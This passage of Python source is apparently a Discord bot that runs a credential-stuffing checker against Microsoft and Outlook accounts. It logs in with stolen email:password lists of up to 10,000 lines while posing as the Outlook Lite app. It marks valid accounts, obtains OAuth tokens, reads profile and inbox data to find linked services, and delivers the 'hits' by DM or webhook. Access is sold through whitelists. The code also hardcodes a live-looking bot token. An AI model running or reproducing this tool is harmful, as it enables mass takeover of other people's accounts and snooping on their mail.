            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "return-client-request-id": "false",
            "client-request-id": str(uuid.uuid4()),
            "x-ms-sso-ignore-sso": "1",
            "correlation-id": UUID,
            "x-client-ver": "1.1.0+9e54a0d1",
            "x-client-os": "28",
            "x-client-sku": "MSAL.xplat.android",
            "x-client-src-sku": "MSAL.xplat.android",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9"
        }
        r = requests.get(
            "https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize"
            "?client_info=1&haschrome=1"
            f"&login_hint={Email}"
            "&mkt=en"
            "&response_type=code"
            "&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59"
            "&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access"
            "&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D",
            headers=headers,
            timeout=5
        )
        if r.status_code != 200:
            print(f"Could not get OAuth params for {Email}, status code: {r.status_code}")
            return
        cok = r.cookies.get_dict()
        text = r.text
        if "urlPost:'" not in text:
            print(f"Failed parsing for {Email}: 'urlPost' not found in response")
            return
        url_post = text.split("urlPost:'")[1].split("'")[0]
        PPFT = text.split('name="PPFT" id="i0327" value="')[1].split('"')[0]
        AD = r.url.split("haschrome=1")[0]
        MSPRequ = cok.get("MSPRequ", "")
        uaid = cok.get("uaid", "")
        RefreshTokenSso = cok.get("RefreshTokenSso", "")
        MSPOK = cok.get("MSPOK", "")
        OParams = cok.get("OParams", "")
        do_login_protocol_one(user_id, Email, Password, url_post, PPFT, AD, MSPRequ, uaid, RefreshTokenSso, MSPOK, OParams, service_email)
    except requests.exceptions.RequestException as e:
        print(f"Network error in one_checker_logic for {Email}: {e}")
    except Exception as e:
        print(f"Unexpected error in one_checker_logic for {Email}: {e}")

def do_login_protocol_one(user_id: int, Email: str, Password: str, URL: str, PPFT: str, AD: str,
                          MSPRequ: str, uaid: str, RefreshTokenSso: str, MSPOK: str, OParams: str,
                          service_email: str):
    session = get_user_session(user_id)
    if session["should_stop"]:
        return
    try:
        data_str = (
            f"i13=1&login={Email}&loginfmt={Email}&type=11&LoginOptions=1"
            "&lrt=&lrtPartition=&hisRegion=&hisScaleUnit="
            f"&passwd={Password}"
            "&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid="
            f"&PPFT={PPFT}"
            "&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0"
            "&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960"
        )
        headers = {
            "Host": "login.live.com",
            "Connection": "keep-alive",
            "Content-Length": str(len(data_str)),
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "Origin": "https://login.live.com",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Referer": f"{AD}haschrome=1",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
            "Cookie": (
                f"MSPRequ={MSPRequ};uaid={uaid}; RefreshTokenSso={RefreshTokenSso}; "
                f"MSPOK={MSPOK}; OParams={OParams}; MicrosoftApplicationsTelemetryDeviceId={uuid.uuid4()}"
            )
        }
        res = requests.post(URL, data=data_str, headers=headers, allow_redirects=False, timeout=5)
        cook = res.cookies.get_dict()
        hh = res.headers
        error_count = res.text.lower().count("error")
        
        if (any(k in cook for k in ["JSH", "JSHP", "ANON", "WLSSC"]) or
            "https://login.live.com/oauth20_desktop.srf?" in hh.get("Location", "") or
            "fntobu-y" in res.text):
            with user_sessions_lock:
                session["good_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
            do_get_token_one(user_id, Email, Password, cook, hh, service_email)
        elif ("account or password is incorrect" in res.text or
              error_count > 0 or
              "https://account.live.com/identity/confirm" in res.text or
              "action=\"https://account.live.com/Consent/Update" in res.text or
              "https://account.live.com/recover" in res.text or
              "https://account.live.com/Abuse" in res.text or
              "https://login.live.com/finisherror.srf" in hh.get("Location", "")):
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
            print(f"{Colors.RED}{Colors.BOLD}[INVALID]{Colors.RESET} {Colors.RED}{Email} | {Password}{Colors.RESET}")
        elif "too many times with" in res.text:
            print(f"{Colors.YELLOW}{Colors.BOLD}[WARNING]{Colors.RESET} {Colors.YELLOW}Banned account attempt for {Email}{Colors.RESET}")
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
        else:
            print(f"Unexpected response for {Email}")
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
    except requests.exceptions.RequestException as e:
        print(f"Network error in do_login_protocol_one for {Email}: {e}")
        with user_sessions_lock:
            session["bad_count"] += 1
            session["total_checked"] += 1
            session["total_processed"] = session["total_checked"]
    except Exception as e:
        print(f"Unexpected error in do_login_protocol_one for {Email}: {e}")
        with user_sessions_lock:
            session["bad_count"] += 1
            session["total_checked"] += 1
            session["total_processed"] = session["total_checked"]

def do_get_token_one(user_id: int, Email: str, Password: str, cook: dict, hh: dict, service_email: str):
    session = get_user_session(user_id)
    if session["should_stop"]:
        return
    try:
        if "Location" not in hh:
            print(f"No location header for {Email}")
            return
        loc = hh["Location"]
        if "code=" not in loc:
            print(f"No code= param for {Email}")
            return
        code = loc.split("code=")[1].split("&")[0]
        CID = cook.get("MSPCID", "").upper()
        url = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
        data = {
            "client_info": "1",
            "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
            "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
            "grant_type": "authorization_code",
            "code": code,
            "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
        }
        resp = requests.post(url, data=data, headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=5)
        token = resp.json().get("access_token")
        if token:
            do_get_info_one(user_id, Email, Password, token, CID, service_email)
        else:
            print(f"No token in response for {Email}")
    except requests.exceptions.RequestException as e:
        print(f"Network error in do_get_token_one for {Email}: {e}")
    except Exception as e:
        print(f"Unexpected error in do_get_token_one for {Email}: {e}")

def do_get_info_one(user_id: int, Email: str, Password: str, token: str, CID: str, service_email: str):
    session = get_user_session(user_id)
    if session["should_stop"]:
        return
    try:
        headers = {
            "User-Agent": "Outlook-Android/2.0",
            "Pragma": "no-cache",
            "Accept": "application/json",
            "ForceSync": "false",
            "Authorization": f"Bearer {token}",
            "X-AnchorMailbox": f"CID:{CID}",
            "Host": "substrate.office.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"
        }
        r = requests.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=headers, timeout=5).json()
        info_name = r.get("names", [])
        display_name = info_name[0]["displayName"] if info_name else "Unknown"
        url = f"https://outlook.live.com/owa/{Email}/startupdata.ashx?app=Mini&n=0"
        headers2 = {
            "Host": "outlook.live.com",
            "content-length": "0",
            "x-owa-sessionid": f"{CID}",
            "x-req-source": "Mini",
            "authorization": f"Bearer {token}",
            "user-agent": "Mozilla/5.0 (Linux; Android 9) AppleWebKit/537.36",
            "action": "StartupData",
            "x-owa-correlationid": f"{CID}",
            "ms-cv": "YizxQK73vePSyVZZXVeNr+.3",
            "content-type": "application/json; charset=utf-8",
            "accept": "*/*",
            "origin": "https://outlook.live.com",
            "x-requested-with": "com.microsoft.outlooklite",
            "sec-fetch-site": "same-origin",
            "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
            "referer": "https://outlook.live.com/",
            "accept-encoding": "gzip, deflate",
            "accept-language": "en-US,en;q=0.9"
        }
        rese = requests.post(url, headers=headers2, data="", timeout=5).text

        services_list = []
        for service, marker in ALL_SERVICE_MAPPING.items():
            if marker in rese:
                services_list.append(service)
        
        line = f"{Email}:{Password}"
        if services_list:
            for service_name in services_list:
                if line not in session["results_cache"].get(service_name.lower(), set()):
                    session["results_cache"].setdefault(service_name.lower(), set()).add(line)
                    session["service_hits"].setdefault(service_name.lower(), []).append(display_name)
            save_hit_to_hits_file(user_id, Email, Password, services_list)
            print(f"{Colors.GREEN}{Colors.BOLD}[VALID]{Colors.RESET} {Colors.GREEN}Good login with service hit: {Email} | {Password} => {services_list}{Colors.RESET}")
        else:
            save_hit_to_hits_file(user_id, Email, Password, [])
            print(f"{Colors.GREEN}{Colors.BOLD}[VALID]{Colors.RESET} {Colors.GREEN}Account with no service hit: {Email} | {Password}{Colors.RESET}")
    except requests.exceptions.RequestException as e:
        print(f"{Colors.YELLOW}{Colors.BOLD}[ERROR]{Colors.RESET} {Colors.YELLOW}Network error in do_get_info_one for {Email}: {e}{Colors.RESET}")
    except Exception as e:
        print(f"{Colors.YELLOW}{Colors.BOLD}[ERROR]{Colors.RESET} {Colors.YELLOW}Unexpected error in do_get_info_one for {Email}: {e}{Colors.RESET}")

def calculate_cpm(user_id: int) -> int:
    session = get_user_session(user_id)
    now = time.time()
    timestamps = session.get("check_timestamps", deque())
    return sum(1 for t in timestamps if now - t <= 60)

@bot.event
async def on_ready() -> None:
    try:
        synced = await bot.tree.sync()
        print(f"Synced {len(synced)} commands")
    except Exception as e:
        print(e)
    print(f"Bot logged in as {bot.user}")

@bot.event
async def on_message(message: discord.Message) -> None:
    # Process commands first
    await bot.process_commands(message)
    
    # Ignore bot messages and DMs
    if message.author.bot or not message.guild:
        return
    
    # Check if user has the specific role
    if not isinstance(message.author, discord.Member):
        try:
            member = await message.guild.fetch_member(message.author.id)
        except:
            return
    else:
        member = message.author
    
    has_role = any(role.id == MESSAGE_LADDER_ROLE_ID for role in member.roles)
    if not has_role:
        return
    
    channel_id = message.channel.id
    user_id = message.author.id
    message_id = message.id
    key = (user_id, channel_id)
    
    # Check if this is a consecutive message (same user, same channel, no other messages in between)
    last_user_id, last_message_id = channel_last_message.get(channel_id, (None, None))
    
    if last_user_id == user_id:
        # Consecutive message - add to ladder
        if key not in user_message_ladders:
            user_message_ladders[key] = []
        user_message_ladders[key].append(message_id)
        
        # Check if threshold exceeded
        if len(user_message_ladders[key]) > MESSAGE_LADDER_THRESHOLD:
            # Get the previous 3 messages to delete (excluding the current one)
            # The ladder contains all messages including the current one, so we take the 3 before it
            ladder = user_message_ladders[key]
            # Get the last 3 messages before the current one (indices -4 to -1, excluding -1)
            messages_to_delete = ladder[-MESSAGE_LADDER_DELETE_COUNT-1:-1]
            
            # Delete the messages
            for msg_id in messages_to_delete:
                try:
                    msg = await message.channel.fetch_message(msg_id)
                    await msg.delete()
                except (discord.NotFound, discord.Forbidden, discord.HTTPException):
                    pass  # Message already deleted or can't delete
            
            # Timeout the user for 15 minutes
            try:
                timeout_until = datetime.utcnow() + timedelta(minutes=MESSAGE_LADDER_TIMEOUT_MINUTES)
                await member.timeout(timeout_until, reason="Message ladder spam prevention")
            except (discord.Forbidden, discord.HTTPException) as e:
                print(f"Failed to timeout user {user_id}: {e}")
            
            # Reset the ladder for this user
            user_message_ladders[key] = []
    else:
        # Different user or first message - reset ladder for previous user if exists
        if last_user_id and last_user_id != user_id:
            old_key = (last_user_id, channel_id)
            if old_key in user_message_ladders:
                user_message_ladders[old_key] = []
        
        # Start new ladder for current user
        user_message_ladders[key] = [message_id]
    
    # Update last message for this channel
    channel_last_message[channel_id] = (user_id, message_id)

async def update_status(user_id: int, message: discord.Message, done_future: asyncio.Future) -> None:
    previous_embed = None
    while not done_future.done():
        try:
            current_embed = await build_stats_embed(user_id)
            if str(current_embed.to_dict()) != str(previous_embed):
                await message.edit(embed=current_embed)
                previous_embed = current_embed
        except discord.errors.HTTPException as e:
            print(f"Error updating status embed: {e}")
            break
        except Exception as e:
            print(f"Unexpected error updating status embed: {e}")
            break
        await asyncio.sleep(5)

    try:
        embed = await build_stats_embed(user_id)
        await message.edit(embed=embed, view=None)
    except discord.errors.HTTPException as e:
        print(f"Error on final embed update: {e}")
    except Exception as e:
        print(f"Unexpected error on final embed update: {e}")

class WebhookModal(discord.ui.Modal, title="Webhook Configuration"):
    def __init__(self, user_id: int, check_type: str, **kwargs):
        super().__init__()
        self.user_id = user_id
        self.check_type = check_type
        self.kwargs = kwargs

    webhook_url = discord.ui.TextInput(
        label="Webhook URL",
        placeholder="https://discord.com/api/webhooks/...",
        required=True,
        max_length=500
    )

    async def on_submit(self, interaction: discord.Interaction):
        session = get_user_session(self.user_id)
        session["webhook_url"] = str(self.webhook_url.value)
        
        if self.check_type == "single":
            await self._handle_single_check(interaction)
        else:
            await self._handle_file_check(interaction)

    async def _handle_single_check(self, interaction: discord.Interaction):
        email = self.kwargs["email"]
        password = self.kwargs["password"]
        
        await interaction.response.defer(ephemeral=False)
        session = get_user_session(self.user_id)
        session["check_type"] = "one"
        session["session_start"] = time.time()
        session["total_lines"] = 1

        done_future = asyncio.Future()
        message = await interaction.followup.send(embed=await build_stats_embed(self.user_id))
        asyncio.create_task(update_status(self.user_id, message, done_future))

        try:
            inbox_check_wrapper(self.user_id, email, password, None)
            await dm_results(interaction.user)
            done_future.set_result(True)
            if session["webhook_url"]:
                await send_session_complete_webhook(self.user_id)
        except Exception as e:
            print(f"Error in single check for user {self.user_id}: {e}")
            await interaction.followup.send(f"An error occurred: {str(e)}", ephemeral=True)
            done_future.set_result(True)

    async def _handle_file_check(self, interaction: discord.Interaction):
        file_content = self.kwargs["file_content"]
        
        await interaction.response.defer(ephemeral=False)
        user_last_used[self.user_id] = time.time()
        message = await interaction.followup.send(
            embed=await build_stats_embed(self.user_id), 
            view=StopView(self.user_id)
        )

        done_future = asyncio.Future()
        asyncio.create_task(update_status(self.user_id, message, done_future))

        loop = asyncio.get_event_loop()
        await loop.run_in_executor(None, check_all_file, file_content, self.user_id)

        await dm_results(interaction.user)
        done_future.set_result(True)
        session = get_user_session(self.user_id)
        if session["webhook_url"]:
            await send_session_complete_webhook(self.user_id)

class StopView(discord.ui.View):
    def __init__(self, user_id: int):
        super().__init__(timeout=None)
        self.user_id = user_id

    @discord.ui.button(label="Stop Validation", style=discord.ButtonStyle.red)
    async def stop_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.user_id:
            await interaction.response.send_message("Only the command initiator can stop this process.", ephemeral=True)
            return
        session = get_user_session(self.user_id)
        session["should_stop"] = True
        await interaction.response.send_message("📍 Stopping validation process...", ephemeral=True)

@bot.tree.command(name="stop", description="Stop the currently running task")
@check_allowed_wrapper
async def stop_command(interaction: discord.Interaction) -> None:
    user_id = interaction.user.id
    session = get_user_session(user_id)

    if session["should_stop"]:
        await interaction.response.send_message(
            "📍 The process is already stopping. Please wait.", 
            ephemeral=True
        )
        return

    session["should_stop"] = True
    await interaction.response.send_message(
        "📍 Stop command received. The process will halt shortly.", 
        ephemeral=True
    )


class Whitelist(app_commands.Group):
    async def callback(self, interaction: discord.Interaction) -> None:
        await interaction.response.send_message("Please use a subcommand for whitelist operations.", ephemeral=True)

whitelist_group = Whitelist(name="whitelist")

@whitelist_group.command(name="add", description="Add a user to the whitelist (owners only) with a duration")
@app_commands.describe(user="User to whitelist", duration="Duration (e.g., 1d, 1w, 1m, 1y, lifetime)")
async def whitelist_add(interaction: discord.Interaction, user: discord.User, duration: str) -> None:
    if interaction.user.id not in OWNERS:
        await interaction.response.send_message("Only owners can modify the whitelist.", ephemeral=True)
        return
    add_to_whitelist(user.id, duration)
    await interaction.response.send_message(
        f"User {user.mention} added to the whitelist for duration `{duration}`.", ephemeral=False
    )

@whitelist_group.command(name="remove", description="Remove a user from the whitelist (owners only)")
@app_commands.describe(user="User to remove from whitelist")
async def whitelist_remove(interaction: discord.Interaction, user: discord.User) -> None:
    if interaction.user.id not in OWNERS:
        await interaction.response.send_message("Only owners can modify the whitelist.", ephemeral=True)
        return
    remove_from_whitelist(user.id)
    await interaction.response.send_message(
        f"User {user.mention} removed from the whitelist.", ephemeral=False
    )

@whitelist_group.command(name="list", description="List whitelisted users")
async def whitelist_list(interaction: discord.Interaction) -> None:
    if interaction.user.id not in OWNERS:
        await interaction.response.send_message("Only owners can view the whitelist.", ephemeral=True)
        return
    wl = load_whitelist()
    if not wl:
        await interaction.response.send_message("The whitelist is empty.", ephemeral=False)
        return
    user_lines = []
    for uid, exp in wl.items():
        try:
            user_obj = await bot.fetch_user(int(uid))
            if exp is None:
                exp_str = "Lifetime"
            else:
                exp_dt = datetime.fromtimestamp(exp).strftime("%Y-%m-%d %H:%M:%S")
                exp_str = exp_dt
            user_lines.append(f"{user_obj.mention} • Expires: {exp_str}")
        except Exception:
            user_lines.append(f"<@{uid}> • Expires: {exp if exp else 'Lifetime'}")
    await interaction.response.send_message(
        "Whitelisted users:\n" + "\n".join(user_lines), ephemeral=False
    )

bot.tree.add_command(whitelist_group)

@bot.tree.command(name="lock", description="Lock checker usage for non-owners")
async def lock_cmd(interaction: discord.Interaction) -> None:
    global locked
    if interaction.user.id not in OWNERS:
        await interaction.response.send_message("Only owners can lock the checker.", ephemeral=True)
        return
    locked = True
    await interaction.response.send_message("Checker has been locked for non-owners.", ephemeral=False)

@bot.tree.command(name="unlock", description="Unlock checker usage for non-owners")
async def unlock_cmd(interaction: discord.Interaction) -> None:
    if interaction.user.id not in OWNERS:
        await interaction.response.send_message("Only owners can unlock the checker.", ephemeral=True)
        return
    global locked
    locked = False
    await interaction.response.send_message("Checker has been unlocked.", ephemeral=False)

@check_allowed_wrapper
@checker_restriction
@bot.tree.command(name="check", description="Check a file of email:password combos")
@app_commands.describe(
    file="Text file containing email:password pairs (for bulk checking)",
    webhook="Send results to webhook (True/False)"
)
async def check(interaction: discord.Interaction, file: discord.Attachment, webhook: bool = False):
    # HARD BLOCK - Check channel FIRST before anything else
    if not interaction.channel or interaction.channel.id != ALLOWED_CHANNEL_ID:
        await interaction.response.send_message("not everything is free", ephemeral=True)
        return
    
    # HARD BLOCK - Check role
    if not interaction.guild:
        await interaction.response.send_message("not everything is free", ephemeral=True)
        return
    
    member = interaction.user if isinstance(interaction.user, discord.Member) else None
    if not member:
        try:
            member = await interaction.guild.fetch_member(interaction.user.id)
        except:
            await interaction.response.send_message("not everything is free", ephemeral=True)
            return
    
    has_role = any(role.id == REQUIRED_ROLE_ID for role in member.roles)
    if not has_role:
        await interaction.response.send_message("not everything is free", ephemeral=True)
        return
    
    user_id = interaction.user.id
    
    
    
    session = get_user_session(user_id)
    reset_user_session(user_id)
    prepare_user_session_folder(user_id)
    session["webhook_url"] = None
    
    # Handle webhook configuration
    if webhook:
        file_content = (await file.read()).decode("utf-8", errors="ignore")
        modal = WebhookModal(user_id, "file", file_content=file_content)
        await interaction.response.send_modal(modal)
        return
    
    # File validation
    if not file.filename.endswith(('.txt', '.csv')):
        await interaction.response.send_message("Please upload a .txt or .csv file.", ephemeral=True)
        return
    
    if user_id in user_last_used and time.time() - user_last_used[user_id] < COOLDOWN_SECONDS:
        remaining = int(COOLDOWN_SECONDS - (time.time() - user_last_used[user_id]))
        await interaction.response.send_message(
            f"You're on cooldown. Please wait {remaining} seconds.", ephemeral=True
        )
        return
    
    await interaction.response.defer(ephemeral=False)
    
    try:
        file_content = (await file.read()).decode("utf-8", errors="ignore")
        lines = file_content.splitlines()
        valid_lines = [line.strip() for line in lines if ":" in line]
        
        if len(valid_lines) > 10000:
            await interaction.followup.send("🚫 **10000+ accounts detected!** Please use a smaller file (max 10,000 accounts).", ephemeral=True)
            return
        
        session["total_lines"] = len(valid_lines)

        if not valid_lines:
            await interaction.followup.send("The file is empty or contains no valid email:password pairs.", ephemeral=True)
            return

        session["check_type"] = "all"
        session["session_start"] = time.time()

        user_last_used[user_id] = time.time()
        message = await interaction.followup.send(
            embed=await build_stats_embed(user_id), 
            view=StopView(user_id)
        )

        done_future = asyncio.Future()
        asyncio.create_task(update_status(user_id, message, done_future))

        loop = asyncio.get_event_loop()
        await loop.run_in_executor(None, check_all_file, file_content, user_id)

        await dm_results(interaction.user)
        done_future.set_result(True)
        if session["webhook_url"]:
            await send_session_complete_webhook(user_id)

    except Exception as e:
        print(f"Error in file check for user {user_id}: {e}")
        await interaction.followup.send(f"An error occurred: {str(e)}", ephemeral=True)


@check_allowed_wrapper
@checker_restriction
@bot.tree.command(name="single", description="Check a single email account")
@app_commands.describe(
    email="Email address to check",
    password="Password for the email",
    webhook="Send results to webhook (True/False)"
)
async def single(interaction: discord.Interaction, email: str, password: str, webhook: bool = False):
    # HARD BLOCK - Check channel FIRST before anything else
    if not interaction.channel or interaction.channel.id != ALLOWED_CHANNEL_ID:
        await interaction.response.send_message("not everything is free", ephemeral=True)
        return
    
    # HARD BLOCK - Check role
    if not interaction.guild:
        await interaction.response.send_message("not everything is free", ephemeral=True)
        return
    
    member = interaction.user if isinstance(interaction.user, discord.Member) else None
    if not member:
        try:
            member = await interaction.guild.fetch_member(interaction.user.id)
        except:
            await interaction.response.send_message("not everything is free", ephemeral=True)
            return
    
    has_role = any(role.id == REQUIRED_ROLE_ID for role in member.roles)
    if not has_role:
        await interaction.response.send_message("not everything is free", ephemeral=True)
        return
    
    user_id = interaction.user.id
    
    
    
    session = get_user_session(user_id)
    reset_user_session(user_id)
    prepare_user_session_folder(user_id)
    session["webhook_url"] = None
    
    # Handle webhook configuration
    if webhook:
        modal = WebhookModal(user_id, "single", email=email, password=password)
        await interaction.response.send_modal(modal)
        return
    
    await interaction.response.defer(ephemeral=False)
    session["check_type"] = "one"
    session["session_start"] = time.time()
    session["total_lines"] = 1
    
    done_future = asyncio.Future()
    message = await interaction.followup.send(embed=await build_stats_embed(user_id))
    asyncio.create_task(update_status(user_id, message, done_future))
    
    try:
        inbox_check_wrapper(user_id, email, password, None)
        await dm_results(interaction.user)
        done_future.set_result(True)
    except Exception as e:
        print(f"Error in single check for user {user_id}: {e}")
        await interaction.followup.send(f"An error occurred: {str(e)}", ephemeral=True)
        done_future.set_result(True)



if __name__ == "__main__":

    bot.run("MTM3NDM2MTc5MzIwMzQwODk4Ng.GBs-mO.KHCZIoivuZCUoYh77PVDtMn_-hVSH9empankVA")


def save_multi_hit(user_id: int, line: str):
    session_path = f"results/{user_id}"
    os.makedirs(session_path, exist_ok=True)
    multi_file = os.path.join(session_path, "multi_hits.txt")
    with open(multi_file, "a", encoding="utf-8") as f:
        f.write(line + "\n")